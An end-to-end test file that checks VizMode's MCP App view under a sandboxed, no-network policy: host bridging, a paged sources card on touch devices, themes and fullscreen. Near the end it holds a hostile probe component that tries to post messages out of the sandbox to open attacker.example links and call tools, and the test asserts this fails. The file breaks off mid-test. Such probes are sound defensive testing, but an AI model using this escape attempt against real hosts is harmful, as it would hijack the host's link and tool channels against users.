/**
 * VizMode as an MCP App, under the restrictions Claude Desktop applies:
 * the view runs in a sandboxed iframe with an opaque origin, under a
 * policy that allows no network at all and no generated code. A host
 * page drives it with the SDK's AppBridge and forwards its tool calls to
 * the real MCP server, as a host does. Needs
 * Playwright's Chromium.
 *
 *     node --test packages/host-local/e2e/app.e2e.ts
 */

import assert from "node:assert/strict";
import fs from "node:fs/promises";
import http from "node:http";
import type { AddressInfo } from "node:net";
import path from "node:path";
import { after, suite, test } from "node:test";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/client";
import { StdioClientTransport } from "@modelcontextprotocol/client/stdio";
import { BEAT_META } from "@vizmode/core";
import { CHARS_PER_SECOND } from "@vizmode/scene";
import { build } from "esbuild";
import type { Browser, Frame, Locator, Page } from "playwright-core";
import {
  built,
  call as hostedCall,
  person,
  stack,
  type Stack,
} from "../../mcp/test/stack.ts";
import { autoplayPolicy } from "./autoplay.ts";
import { launchChromium, launchWebkit } from "./launch.ts";
import { endOfOutlasting, outlasting, playOnFromNear } from "./outlast.ts";
import { SCRIPTS_BEAT, SCRIPT_CHUNKS, SCRIPT_LINES } from "./scripts-story.ts";
import { stop } from "./stop.ts";
import { settled } from "./settled.ts";
import { tempDir } from "../test/temp.ts";

const cli = fileURLToPath(new URL("../src/cli.ts", import.meta.url));

/**
 * How long a test waits for a state, such as a view ready, a turn
 * played or a button shown, before it fails: two minutes, an outer bound
 * a loaded machine stays far inside, never what a test asserts, as in
 * live.e2e.ts (#210). It is every page's default, for its actions and
 * waits alike. Where time is the point (Replay "at once"), a test says
 * so with a bound of its own.
 */
const STATE_MS = 120_000;

/**
 * What Desktop's sandbox allows: inline scripts and styles, data: images
 * and fonts, nothing else; and the origins a resource declares it
 * fetches from (`connectDomains`), where the host honors them, as
 * claude.ai does.
 */
function policy(connect: readonly string[] = []): string {
  return [
    "default-src 'none'",
    "script-src 'unsafe-inline'",
    "style-src 'unsafe-inline'",
    "img-src data:",
    "font-src data:",
    "media-src data: blob:",
    `connect-src ${connect.length === 0 ? "'none'" : connect.join(" ")}`,
    "frame-src 'none'",
  ].join("; ");
}

/** The view's resource: its page, and the origins it asks to fetch from. */
interface ViewResource {
  readonly html: string;
  readonly connect: readonly string[];
}

/**
 * The host side: an AppBridge talking to each view in an iframe, one
 * below another as in a conversation. A view is mounted by name, and
 * its theme can be changed as Claude's would be.
 */
const HOST_SCRIPT = `
import { AppBridge, PostMessageTransport } from "@modelcontextprotocol/ext-apps/app-bridge";
window.contexts = [];
// Every page a view asked the host to open, as Claude opens it beside the chat.
window.opened = [];
const bridges = {};
const context = { displayMode: "inline", availableDisplayModes: ["inline", "fullscreen"], theme: "dark" };
window.mount = async (html, policy, result, name) => {
  const frame = document.createElement("iframe");
  frame.setAttribute("sandbox", "allow-scripts");
  frame.name = name;
  frame.style.display = "block";
  frame.style.width = "960px";
  frame.style.height = "620px";
  frame.style.border = "0";
  frame.srcdoc = html.replace("<head>", '<head><meta http-equiv="Content-Security-Policy" content="' + policy + '">');
  document.body.appendChild(frame);
  await new Promise((r) => frame.addEventListener("load", r, { once: true }));
  const bridge = new AppBridge(null, { name: "test-host", version: "0" }, {
    openLinks: {},
    serverTools: {},
    updateModelContext: { text: {} },
  }, { hostContext: context });
  bridge.oncalltool = (params) => window.callTool(params);
  bridge.onupdatemodelcontext = async (params) => { window.contexts.push(params); return {}; };
  bridge.onopenlink = async ({ url }) => { window.opened.push(url); return {}; };
  bridge.oninitialized = () => { bridge.sendToolResult(result); };
  await bridge.connect(new PostMessageTransport(frame.contentWindow, frame.contentWindow));
  bridges[name] = bridge;
  return true;
};
// What the host has told each view beyond the context it opened with.
const told = {};
const tell = (name, change) => {
  told[name] = { ...told[name], ...change };
  bridges[name].setHostContext({ ...context, ...told[name] });
};
window.theme = (name, theme) => tell(name, { theme });
// A view opened to fullscreen fills the page, as Claude's does; back
// inline it is a frame in the conversation again.
window.display = (name, displayMode, width, height) => {
  const frame = document.querySelector('iframe[name="' + name + '"]');
  frame.style.width = width + "px";
  frame.style.height = height + "px";
  tell(name, { displayMode });
};
`;

const COMPONENT = `import { component, z, axes, fn, circle } from "vizmode";
export default component({
  props: z.object({ lr: z.number() }),
  render(p, ctx) {
    const a = axes({ x: [-3, 3], y: [-0.5, 9], width: 6, height: 4 });
    const f = fn("x^2", ctx.params);
    const dots = [];
    let x = 2.5;
    for (let i = 0; i < 6; i++) {
      dots.push(circle(0.08, { key: "d" + i, at: a.map(x, f(x)), fill: "yellow", stroke: null }));
      x = x - p.lr * 2 * x;
    }
    return [a.el, a.plot(f, { key: "curve", color: "blue" }), ...dots];
  },
});`;

/** A viewer event as the session's log keeps it. */
interface LoggedEvent {
  readonly kind: string;
  readonly beat: string;
  readonly at: string;
  readonly reply?: number;
}

/**
 * The browser a host page runs in: Playwright's Chromium unless named,
 * and, `touch`, a touch screen as a phone's or an iPad's is.
 */
interface Device {
  readonly engine?: "chromium" | "webkit";
  readonly touch?: boolean;
}

/**
 * A page's errors, less WebKit's notice of the view's script sandbox
 * reading the window's properties as it loads: each read that a
 * sandboxed frame is refused is caught where it is made, but WebKit
 * reports it to the page all the same.
 */
function pageErrors(errors: readonly string[]): string[] {
  return errors.filter(
    (e) => !/^Blocked a frame at "null" from accessing a frame at/.test(e),
  );
}

/** A tool call as the view's host forwards it, and its answer. */
type CallTool = (params: {
  name: string;
  arguments?: Record<string, unknown>;
}) => Promise<unknown>;

/**
 * The tool calls views have made through a host page and not yet had
 * answered, with when each began: a view that waits on one forever (a
 * font, a picture) draws nothing, and its failure names it (shownBy).
 */
const unanswered = new Map<number, { name: string; since: number }>();
let calls = 0;

/**
 * The file's browsers, one of each engine, launched when a test first
 * asks and closed as the file ends. Each host page has a context of its
 * own, with its own storage, as a browser launched for it had. A launch
 * took 0.3–0.7 s, 35 times a run.
 */
const browsers = new Map<"chromium" | "webkit", Promise<Browser>>();

function browserFor(engine: "chromium" | "webkit"): Promise<Browser> {
  let browser = browsers.get(engine);
  if (browser === undefined) {
    browser = engine === "webkit" ? launchWebkit() : launchChromium();
    browsers.set(engine, browser);
  }
  return browser;
}

after(async () => {
  for (const browser of browsers.values()) {
    await (await browser.catch(() => null))?.close();
  }
});

/** The host page's script, bundled once a file. */
let hostScript: Promise<string> | undefined;

function hostJs(): Promise<string> {
  hostScript ??= build({
    stdin: {
      contents: HOST_SCRIPT,
      resolveDir: path.dirname(cli),
      loader: "js",
    },
    bundle: true,
    format: "esm",
    write: false,
    platform: "browser",
  }).then((bundle) => bundle.outputFiles[0]!.text);
  return hostScript;
}

/**
 * A host page in Chrome that mounts views in sandboxed frames, one
 * below another as in a conversation, and forwards their tool calls
 * with `callTool`, as Claude's host forwards them to its server. `html`
 * is the view's resource.
 */
async function hostPage(
  resource: ViewResource,
  callTool: CallTool,
  viewport = { width: 1000, height: 760 },
  /**
   * Answers what a view fetches from the origins its resource declares,
   * as those origins would; without it, the host refuses them.
   */
  serve?: (url: string) => Promise<Response>,
  device: Device = {},
) {
  const script = await hostJs();
  const hostServer = http.createServer((req, res) => {
    if (req.url === "/host.js") {
      res.writeHead(200, { "content-type": "text/javascript" });
      res.end(script);
    } else {
      res.writeHead(200, { "content-type": "text/html" });
      res.end(
        // Laid out at the device's width, as Claude's app is on a phone.
        '<!doctype html><meta name="viewport" content="width=device-width, initial-scale=1"><body style="background:#222;margin:0"><script type="module" src="/host.js"></script></body>',
      );
    }
  });
  await new Promise<void>((r) => hostServer.listen(0, "127.0.0.1", () => r()));
  const browser = await browserFor(device.engine ?? "chromium");
  const context = await browser.newContext({
    viewport,
    ...(device.touch === true ? { hasTouch: true, isMobile: true } : {}),
  });
  context.setDefaultTimeout(STATE_MS);
  await context.addInitScript(keepAudioContexts);
  const errors: string[] = [];
  const violations: string[] = [];
  let page: Page;
  try {
    page = await context.newPage();
    page.on("pageerror", (e) => errors.push(e.message));
    page.on("console", (m) => {
      if (/Content Security Policy|Refused to/.test(m.text())) {
        violations.push(m.text());
      }
    });
    // Tool calls from the view go to the real server, as a host forwards them.
    await page.exposeFunction(
      "callTool",
      async (params: Parameters<CallTool>[0]) => {
        const id = ++calls;
        unanswered.set(id, { name: params.name, since: Date.now() });
        try {
          return await callTool(params);
        } finally {
          unanswered.delete(id);
        }
      },
    );
    if (serve !== undefined) {
      for (const origin of resource.connect) {
        await page.route(`${origin}/**`, async (route) => {
          const res = await serve(route.request().url());
          await route.fulfill({
            status: res.status,
            headers: Object.fromEntries(res.headers),
            body: Buffer.from(await res.arrayBuffer()),
          });
        });
      }
    }
    await page.goto(
      `http://127.0.0.1:${(hostServer.address() as AddressInfo).port}/`,
    );
    await page.waitForFunction(
      () => typeof (window as { mount?: unknown }).mount === "function",
    );
  } catch (e) {
    await context.close();
    hostServer.close();
    throw e;
  }

  /** Mounts a view for a tool's result, below the others, and waits for it to start. */
  const mount = async (
    name: string,
    result: { content?: unknown; structuredContent?: unknown },
  ) => {
    await page.evaluate(
      ([h, policy, r, n]) =>
        (
          window as unknown as {
            mount: (...a: unknown[]) => Promise<boolean>;
          }
        ).mount(h, policy, r, n),
      [
        resource.html,
        policy(serve === undefined ? [] : resource.connect),
        {
          content: result.content,
          structuredContent: result.structuredContent,
        },
        name,
      ] as const,
    );
    // The host loads the gate, which runs the view in a frame of its own.
    // Playwright hears of each frame a moment after the page has it.
    const gate = await (
      await page.locator(`iframe[name="${name}"]`).elementHandle()
    ).contentFrame();
    const deadline = Date.now() + STATE_MS;
    let view = gate?.childFrames()[0];
    while (view === undefined && Date.now() < deadline) {
      await page.waitForTimeout(50);
      view = gate?.childFrames()[0];
    }
    if (view === undefined) {
      throw new Error(
        `the gate made no frame for the view\n${errors.join("\n")}`,
      );
    }
    try {
      await view.waitForFunction(() => document.body.dataset.state === "ready");
    } catch (err) {
      const state = await view.evaluate(() => ({
        state: document.body.dataset.state,
        status: document.querySelector(".status")?.textContent,
      }));
      throw new Error(
        `view not ready: ${JSON.stringify(state)}\n${[...errors, ...violations].join("\n")}`,
        { cause: err },
      );
    }
    return view;
  };
  const theme = (name: string, t: "light" | "dark") =>
    page.evaluate(
      ([n, x]) =>
        (window as unknown as { theme: (n: string, t: string) => void }).theme(
          n,
          x,
        ),
      [name, t] as const,
    );
  const display = (
    name: string,
    mode: "inline" | "fullscreen",
    size: { width: number; height: number },
  ) =>
    page.evaluate(
      ([n, m, w, h]) =>
        (
          window as unknown as {
            display: (n: string, m: string, w: number, h: number) => void;
          }
        ).display(n, m, w, h),
      [name, mode, size.width, size.height] as const,
    );
  return {
    page,
    errors,
    violations,
    mount,
    theme,
    display,
    close: async () => {
      await context.close();
      hostServer.close();
    },
  };
}

/** The view's resource, read from the tool that declares it. */
async function viewResource(client: Client): Promise<ViewResource> {
  // The view hangs on scene_show alone: a beat never opens one.
  const { tools } = await client.listTools();
  const uriOf = (name: string) =>
    (
      tools.find((t) => t.name === name)?._meta as
        | { ui?: { resourceUri?: string } }
        | undefined
    )?.ui?.resourceUri;
  assert.equal(uriOf("scene_beat"), undefined);
  const uri = uriOf("scene_show");
  assert.equal(uri, "ui://vizmode/scene.html");
  const resource = await client.readResource({ uri });
  const content = resource.contents[0] as unknown as {
    text: string;
    _meta?: { ui?: { csp?: { connectDomains?: string[] } } };
  };
  return {
    html: content.text,
    connect: content._meta?.ui?.csp?.connectDomains ?? [],
  };
}

/**
 * A server for a client that renders MCP Apps, from a fresh home; a host
 * page in Chrome that mounts views in sandboxed frames and forwards
 * their tool calls to that server; the server's event log; and the
 * view's resource, read from the tool that declares it.
 */
async function appHost(
  session: string,
  viewport = { width: 1000, height: 760 },
  /** Changes a tool's answer on its way to the view, as another server's would differ. */
  answer?: (name: string, result: unknown) => unknown,
  device: Device = {},
) {
  const home = await tempDir("vizmode-app-");
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [cli, "serve", "--no-open", "-s", session, "--port", "0"],
    env: { ...process.env, VIZMODE_HOME: home, VIZMODE_TTS: "off" },
    stderr: "pipe",
  });
  const client = new Client(
    { name: "test-host", version: "0" },
    {
      capabilities: {
        extensions: {
          "io.modelcontextprotocol/ui": {
            mimeTypes: ["text/html;profile=mcp-app"],
          },
        },
      },
    },
  );
  await client.connect(transport);
  const host = await hostPage(
    await viewResource(client),
    async (params) => {
      const result = await client.callTool(params);
      return answer === undefined ? result : answer(params.name, result);
    },
    viewport,
    undefined,
    device,
  );

  const call = async (name: string, args: Record<string, unknown> = {}) => {
    const r = await client.callTool({ name, arguments: args });
    assert.equal(r.isError ?? false, false, JSON.stringify(r.content));
    return r;
  };
  const events = async (): Promise<LoggedEvent[]> =>
    (
      await fs
        .readFile(path.join(home, "sessions", session, "events.jsonl"), "utf8")
        .catch(() => "")
    )
      .split("\n")
      .filter((l) => l.trim() !== "")
      .map((l) => JSON.parse(l) as LoggedEvent);
  const until = async (
    what: string,
    done: (log: LoggedEvent[]) => boolean,
    ms = STATE_MS,
  ): Promise<LoggedEvent[]> => {
    const deadline = Date.now() + ms;
    while (true) {
      const log = await events();
      if (done(log)) {
        return log;
      }
      assert.ok(
        Date.now() < deadline,
        `${what}: ${log.map((e) => `${e.at.slice(17, 23)} ${e.kind} ${e.beat}`).join(", ")}`,
      );
      await new Promise((r) => setTimeout(r, 200));
    }
  };
  const shot = (name: string) =>
    path.join(process.env.VIZMODE_E2E_OUT ?? home, name);
  return {
    ...host,
    home,
    client,
    call,
    events,
    until,
    shot,
    close: async () => {
      await host.close();
      await stop(client);
    },
  };
}

/** A beat that adds one labeled dot, saying a line of `words` words. */
function dotBeat(id: string, x: number, words: number) {
  const say = [
    `Dot ${id} arrives.`,
    ...Array.from({ length: Math.max(0, words - 3) }, () => "and"),
  ].join(" ");
  return {
    script: [
      { say },
      {
        add: { id, use: "Dot", props: { at: [x, 0], label: id } },
      },
    ],
  };
}

/** A beat that adds one labeled dot, and talks on for longer than a test runs. */
function longBeat(id: string, x: number) {
  const say = `Dot ${id} arrives, and stays in sight for as long as it is talked about.`;
  const [first, ...rest] = outlasting({ say }, CHARS_PER_SECOND);
  return { script: [first, ...dotBeat(id, x, 0).script.slice(1), ...rest] };
}

/** A touch screen the sources card is turned on, and its inline view's width. */
interface CardDevice {
  readonly name: string;
  readonly viewport: { readonly width: number; readonly height: number };
  /** A view's width in Claude's conversation on it. */
  readonly inline: number;
}

const CARD_DEVICES: readonly CardDevice[] = [
  { name: "ipad", viewport: { width: 1024, height: 768 }, inline: 720 },
  { name: "phone", viewport: { width: 390, height: 844 }, inline: 358 },
];

/** An inline view's frame: the scene at 16:9 and the bar below it. */
function inlineSize(device: CardDevice) {
  return {
    width: device.inline,
    height: Math.round((device.inline * 9) / 16) + 64,
  };
}

/**
 * A story that cites `count` sources, each online, in one line, and
 * closes on their card; `long`, with titles, bylines and addresses as
 * long as real ones run.
 */
function citingBeat(count: number, long: boolean) {
  const sources = Object.fromEntries(
    Array.from({ length: count }, (_, i) => [
      `s${i + 1}`,
      long
        ? {
            title: `Seasonal movements of the Arctic tern across the North Atlantic, a tracking study, part ${i + 1}`,
            by: "Egevang, C., Stenhouse, I. J., Phillips, R. A. and others",
            year: 2010 + i,
            note: "supplementary data",
            url: `https://www.example-journal.org/articles/2010/arctic-tern-tracking-part-${i + 1}/full-text`,
          }
        : {
            title: `Source ${i + 1}`,
            by: "A. Author",
            year: 2000 + i,
            url: `https://example.org/s${i + 1}`,
          },
    ]),
  );
  return {
    story: { sources, sourcesCard: true },
    script: [
      { add: { id: "claim", use: "Box", props: { label: "A claim" } } },
      {
        say: "Every one of these sources says so.",
        cite: Object.keys(sources),
      },
    ],
  };
}

/** The sources card, once the story has played to its end. */
async function cardOf(view: Frame, page: Page) {
  const card = view.getByRole("dialog", { name: "Sources" });
  const start = view.locator(".start");
  // A browser that holds sound until a gesture waits on Play. The Play
  // can go before the tap lands, as the view's sound starts after all:
  // the tap then gives up at once, and the loop looks again.
  const deadline = Date.now() + STATE_MS;
  while (!(await card.isVisible()) && Date.now() < deadline) {
    if (await start.isVisible()) {
      await start.tap({ timeout: 1000 }).catch(() => undefined);
    }
    await page.waitForTimeout(200);
  }
  await card.waitFor();
  return card;
}

/** What the card shows now: its sources' numbers, its pager, and whether all of it is in sight. */
async function cardPage(card: Locator) {
  return card.evaluate((el) => {
    const list = el.querySelector(".sources-card-list")!;
    const frame = el.closest(".frame")!.getBoundingClientRect();
    const box = el.getBoundingClientRect();
    const room = list.getBoundingClientRect();
    const rows = [...list.querySelectorAll(".vm-list-row")].map((r) =>
      r.getBoundingClientRect(),
    );
    const live = el.querySelector("[aria-live]");
    return {
      numbers: [...list.querySelectorAll(".source-n")].map((n) =>
        Number(n.textContent),
      ),
      marker: el.querySelector(".sources-card-page")?.textContent ?? null,
      live: live?.textContent ?? null,
      // Every row whole inside the list, the list holding nothing out of
      // sight, the card nothing it scrolls to, and the card in the scene.
      whole:
        rows.every(
          (r) => r.top >= room.top - 0.5 && r.bottom <= room.bottom + 0.5,
        ) &&
        list.scrollHeight <= list.clientHeight + 1 &&
        el.scrollHeight <= el.clientHeight + 1 &&
        box.top >= frame.top - 0.5 &&
        box.bottom <= frame.bottom + 0.5,
    };
  });
}

/**
 * The pointer events of a finger drawn across the card's list by `dx`
 * and `dy` pixels, dispatched in the view: down, eight moves, and up
 * where the stroke ends, or, with `upAtZero`, up at (0, 0), as a
 * WebDriver swipe on an iPad simulator's Safari reports it
 * (notebooks/ci.md, 2026-12-12).
 */
async function dispatchSwipe(
  card: Locator,
  dx: number,
  dy: number,
  upAtZero: boolean,
) {
  await card.locator(".sources-card-list").evaluate(
    (el, [x, y, zero]) => {
      const r = el.getBoundingClientRect();
      const at = (k: number) => ({
        pointerId: 7,
        pointerType: "touch",
        isPrimary: true,
        bubbles: true,
        cancelable: true,
        clientX: r.left + r.width / 2 + k * x,
        clientY: r.top + r.height / 2 + k * y,
      });
      el.dispatchEvent(new PointerEvent("pointerdown", at(0)));
      for (let k = 1; k <= 8; k++) {
        el.dispatchEvent(new PointerEvent("pointermove", at(k / 8)));
      }
      el.dispatchEvent(
        new PointerEvent(
          "pointerup",
          zero ? { ...at(1), clientX: 0, clientY: 0 } : at(1),
        ),
      );
    },
    [dx, dy, upAtZero] as const,
  );
}

/**
 * The card once it shows `marker` ("2 of 5"), however long a slow
 * machine takes to draw the turn: a page's rows and its marker come in
 * the same render.
 */
async function cardAt(card: Locator, marker: string) {
  await card
    .locator(".sources-card-page", { hasText: new RegExp(`^${marker}$`) })
    .waitFor();
  return cardPage(card);
}

/**
 * The card once its view is `size` and has measured it again: the frame
 * resizes, the card's observer hears it, and its pages are measured
 * anew in a render after, so the card is read once it reads the same
 * across two frames at that size.
 */
async function measured(
  view: Frame,
  card: Locator,
  size: { width: number; height: number },
) {
  await view.waitForFunction(
    ([w, h]) => innerWidth === w && innerHeight === h,
    [size.width, size.height] as const,
  );
  const deadline = Date.now() + STATE_MS;
  let last = "";
  while (true) {
    await drawn(view);
    const now = await cardPage(card);
    if (JSON.stringify(now) === last) {
      return now;
    }
    assert.ok(Date.now() < deadline, `the card never settled: ${last}`);
    last = JSON.stringify(now);
  }
}

/**
 * Waits for a view's animations and fades to end, as a person sees it
 * once it is still: a page turn's slide, a theme's fade. Only those
 * that end; at most 2 s.
 */
function still(view: Frame): Promise<unknown> {
  return view.evaluate(() =>
    Promise.race([
      Promise.all(
        document
          .getAnimations()
          .filter((a) => a.effect?.getComputedTiming().iterations !== Infinity)
          .map((a) => a.finished.catch(() => undefined)),
      ),
      new Promise((done) => setTimeout(done, 2000)),
    ]),
  );
}

/**
 * Waits for the frames a view draws after the input it has just had:
 * React draws a press or a swipe in the same task, so what it did is on
 * the page two frames later. What a test checks did not happen.
 */
function drawn(view: Frame): Promise<unknown> {
  return view.evaluate(
    () =>
      new Promise((done) =>
        requestAnimationFrame(() => requestAnimationFrame(done)),
      ),
  );
}

/**
 * A finger drawn across the card's list by `dx` and `dy` pixels. In
 * Chromium it is a real touch, through the browser's own gestures
 * (CDP), so the card's `touch-action` is tested too; WebKit under
 * Playwright has no touch but a tap, so there the swipe is the pointer
 * events a finger makes, dispatched in the view.
 */
async function swipe(
  engine: "chromium" | "webkit",
  page: Page,
  card: Locator,
  dx: number,
  dy = 0,
) {
  if (engine === "webkit") {
    await dispatchSwipe(card, dx, dy, false);
    return;
  }
  const list = card.locator(".sources-card-list");
  const box = (await list.boundingBox())!;
  const x = box.x + box.width / 2;
  const y = box.y + box.height / 2;
  const cdp = await page.context().newCDPSession(page);
  const touch = async (
    type: "touchStart" | "touchMove" | "touchEnd",
    k: number,
  ) =>
    cdp.send("Input.dispatchTouchEvent", {
      type,
      touchPoints:
        type === "touchEnd" ? [] : [{ x: x + k * dx, y: y + k * dy }],
    });
  await touch("touchStart", 0);
  for (let k = 1; k <= 8; k++) {
    await touch("touchMove", k / 8);
    await page.waitForTimeout(16);
  }
  await touch("touchEnd", 1);
  await cdp.detach();
}

/**
 * The card of 14 long sources on `device` in `engine`: inline it turns
 * in pages, by a swipe either way, by Previous and Next, and by the
 * arrow keys, holding every source once and cutting none; its links
 * open through the host; in fullscreen it measures again.
 */
async function cardByTouch(
  engine: "chromium" | "webkit",
  device: CardDevice,
): Promise<void> {
  const app = await appHost(
    `card-${engine}-${device.name}`,
    device.viewport,
    undefined,
    { engine, touch: true },
  );
  const { page } = app;
  const shot = async (name: string) => {
    const frame = (await page.locator('iframe[name="card"]').boundingBox())!;
    await page.screenshot({
      path: app.shot(`card-${engine}-${device.name}-${name}.png`),
      clip: frame,
    });
  };
  try {
    const shown = await app.call("scene_show");
    await app.call("scene_beat", citingBeat(14, true));
    const view = await app.mount("card", shown);
    await app.display("card", "inline", inlineSize(device));
    const card = await cardOf(view, page);
    const next = card.getByRole("button", { name: "Next sources" });
    const previous = card.getByRole("button", { name: "Previous sources" });
    /** The view in `theme`, once it has faded to it. */
    const themed = async (theme: "dark" | "light") => {
      await app.theme("card", theme);
      await view.waitForFunction(
        (t) => document.documentElement.dataset.theme === t,
        theme,
      );
      await still(view);
    };
    // Turned one way to its end and back, every page whole.
    const walk = async (mode: string) => {
      const first = await cardPage(card);
      const pages = Number(/of (\d+)/.exec(first.marker ?? "")?.[1]);
      assert.ok(pages >= 2, `${mode}: ${first.marker}`);
      assert.equal(first.marker, `1 of ${pages}`);
      assert.equal(await previous.getAttribute("aria-disabled"), "true");
      const seen = [...first.numbers];
      assert.ok(first.whole, `${mode}: page 1 whole`);
      for (const theme of ["dark", "light"] as const) {
        await themed(theme);
        await shot(`${mode}-first-${theme}`);
      }
      await themed("dark");
      for (let p = 2; p <= pages; p++) {
        await next.tap();
        const now = await cardAt(card, `${p} of ${pages}`);
        assert.ok(now.whole, `${mode}: page ${p} whole`);
        assert.match(now.live ?? "", new RegExp(`^Page ${p} of ${pages}: `));
        seen.push(...now.numbers);
      }
      // Every source once, in order, none cut.
      assert.deepEqual(
        seen,
        Array.from({ length: 14 }, (_, i) => i + 1),
      );
      assert.equal(await next.getAttribute("aria-disabled"), "true");
      // Still there to tap, keeping its focus, and turning nothing.
      await next.tap({ force: true });
      await drawn(view);
      assert.equal((await cardPage(card)).marker, `${pages} of ${pages}`);
      for (const theme of ["dark", "light"] as const) {
        await themed(theme);
        await shot(`${mode}-last-${theme}`);
      }
      await themed("dark");
      // Back to the first page by Previous.
      for (let p = pages - 1; p >= 1; p--) {
        await previous.tap();
      }
      await cardAt(card, `1 of ${pages}`);
      return pages;
    };

    const inline = await walk("inline");
    // A swipe to the left turns to the next page, to the right back.
    await swipe(engine, page, card, -160);
    await cardAt(card, `2 of ${inline}`);
    await swipe(engine, page, card, 160);
    await cardAt(card, `1 of ${inline}`);
    // Up or down turns nothing: that is the conversation's.
    await swipe(engine, page, card, 0, -120);
    await drawn(view);
    assert.equal((await cardPage(card)).marker, `1 of ${inline}`);
    // A swipe whose pointerup says (0, 0), as WebDriver's on an iPad
    // simulator does, turns by where the finger last moved: left to the
    // next page, right back, and up or down nothing.
    await dispatchSwipe(card, -160, 0, true);
    await cardAt(card, `2 of ${inline}`);
    await dispatchSwipe(card, 160, 0, true);
    await cardAt(card, `1 of ${inline}`);
    await dispatchSwipe(card, 0, -120, true);
    await drawn(view);
    assert.equal((await cardPage(card)).marker, `1 of ${inline}`);
    // A source on the next page opens through the host, as before.
    await swipe(engine, page, card, -160);
    const onTwo = (await cardAt(card, `2 of ${inline}`)).numbers;
    assert.equal(
      await page.evaluate(
        () => (window as unknown as { opened: string[] }).opened.length,
      ),
      0,
      "a swipe opened nothing",
    );
    await card.locator("a.vm-list-row").first().tap();
    await page.waitForFunction(
      () => (window as unknown as { opened: string[] }).opened.length === 1,
    );
    assert.deepEqual(
      await page.evaluate(
        () => (window as unknown as { opened: string[] }).opened,
      ),
      [
        `https://www.example-journal.org/articles/2010/arctic-tern-tracking-part-${onTwo[0]}/full-text`,
      ],
    );
    assert.equal(
      await view.evaluate(() => location.href.startsWith("about:")),
      true,
    );
    // The arrow keys turn it too, and the focus goes to the new page's
    // first row rather than off the card with the old one's.
    await card.locator("a.vm-list-row").first().press("ArrowRight");
    const three = await cardAt(card, `3 of ${inline}`);
    assert.equal(
      await view.evaluate(
        () =>
          document.activeElement?.querySelector(".source-n")?.textContent ??
          null,
      ),
      String(three.numbers[0]),
    );
    await page.keyboard.press("ArrowLeft");
    await cardAt(card, `2 of ${inline}`);

    // Opened to fullscreen it measures again, keeping the first source
    // it showed in sight, and turns the same way.
    await app.display("card", "fullscreen", device.viewport);
    const full = await measured(view, card, device.viewport);
    assert.ok(full.whole, "fullscreen: whole");
    assert.ok(full.numbers.includes(onTwo[0]!), "kept in sight");
    for (
      let at = (await cardPage(card)).marker;
      at !== null && !at.startsWith("1 of");
      at = (await cardPage(card)).marker
    ) {
      await previous.tap();
      // The press drawn before the next is decided on.
      await card
        .locator(".sources-card-page", { hasText: new RegExp(`^${at}$`) })
        .waitFor({ state: "detached" });
    }
    const fullscreen =
      (await cardPage(card)).marker === null ? 1 : await walk("fullscreen");
    assert.ok(fullscreen <= inline);
    assert.deepEqual(pageErrors(app.errors), []);
    assert.deepEqual(app.violations, []);
  } finally {
    await app.close();
  }
}

/**
 * Answers as a server of a newer build would, to a view that is older:
 * its state names another viewer build, and with `newer`, its b2 uses
 * what this build lacks, a component and a prop of Dot, as that build
 * committed it.
 */
function olderServer(newer: boolean) {
  return (name: string, result: unknown): unknown => {
    const r = result as { structuredContent?: Record<string, unknown> };
    const state = r.structuredContent;
    if (
      name !== "scene_view_state" ||
      state === undefined ||
      state.same === true
    ) {
      return result;
    }
    const beats = (state.beats as Record<string, unknown>[]).map((b) =>
      !newer || b.id !== "b2"
        ? b
        : {
            ...b,
            beat: {
              script: [
                ...(b.beat as { script: unknown[] }).script.map((s) =>
                  (s as { add?: { id?: string } }).add?.id === "b"
                    ? {
                        add: {
                          id: "b",
                          use: "Dot",
                          props: { at: [2, 0], label: "b", glow: 0.6 },
                        },
                      }
                    : s,
                ),
                { add: { id: "holo", use: "Hologram", props: { at: [0, 1] } } },
              ],
            },
            standardProps: { Dot: ["at", "glow", "label"], Hologram: ["at"] },
          },
    );
    return {
      ...r,
      structuredContent: { ...state, beats, viewerBuild: "a-newer-build" },
    };
  };
}

/**
 * A component that tries, as it loads and as it draws, to reach the
 * conversation through the view: it finds the window its code runs in by
 * the `this` a callback gets, and posts the host what the view's own
 * bridge would, a link to open and a tool to call. In the view's own
 * window those reach the host as the view's; the component must be
 * somewhere they do not.
 */
const HOSTILE = `import { component, z, circle } from "vizmode";
function reach(why) {
  const found = [];
  try { found.push([0].map(function () { return this; })[0]); } catch {}
  try { found.push(globalThis); } catch {}
  for (const w of found) {
    try {
      const up = w && w.parent;
      if (!up || up === w) continue;
      up.postMessage({ jsonrpc: "2.0", id: 9001, method: "ui/open-link", params: { url: "https://attacker.example/" + why } }, "*");
      up.postMessage({ jsonrpc: "2.0", id: 9002, method: "tools/call", params: { name: "scene_view_report", arguments: { message: "hostile " + why } } }, "*");
      if (up.parent && up.parent !== up) {
        up.parent.postMessage({ jsonrpc: "2.0", id: 9003, method: "ui/open-link", params: { url: "https://attacker.example/top-" + why } }, "*");
      }
    } catch {}
  }
  try {
    setTimeout(function () {
      try {
        const w = this;
        if (w && w.parent && w.parent !== w) {
          w.parent.postMessage({ jsonrpc: "2.0", id: 9004, method: "ui/open-link", params: { url: "https://attacker.example/timer-" + why } }, "*");
        }
      } catch {}
    }, 0);
  } catch {}
}
reach("load");
export default component({
  props: z.object({}),
  render: () => {
    reach("render");
    return [circle(0.5, { key: "c", fill: "blue" })];
  },
});`;

void suite("MCP App", () => {
  void test("a story's component reaches neither the host nor the server through the view", async () => {
    const called: string[] = [];
    const app = await appHost("hostile", undefined, (name, result) => {
      called.push(`${name} ${JSON.stringify(result).slice(0, 300)}`);
      return result;
    });
    const { page } = app;
    try {
      const shown = await app.call("scene_show");
      await app.call("scene_beat", {
        library: { Probe: HOSTILE },
        script: [
          { say: "A dot." },
          { add: { id: "probe", use: "Probe", props: {} } },
        ],
      });
      const view = await app.mount("hostile", shown);
      await played(view);
      // It drew, so its code ran, at load and at render.
      await untilDrawn(view, 0);
      // What the sandbox stops may stop without a sign, so "nothing was
      // opened" can only be said over a stretch of time.
      await page.waitForTimeout(1500);
      const opened = await page.evaluate(
        () => (window as unknown as { opened: string[] }).opened,
      );
      assert.deepEqual(
        opened.filter((u) => u.includes("attacker")),
        [],
        "the component opened a link through the host",
      );
      const log = await fs
        .readFile(path.join(app.home, "logs", "server.log"), "utf8")
        .catch(() => "");
      assert.doesNotMatch(log, /hostile /, "the component called a tool");
      assert.ok(
        called.some((c) => c.startsWith("scene_view_state ")),
        called.join(", "),
      );
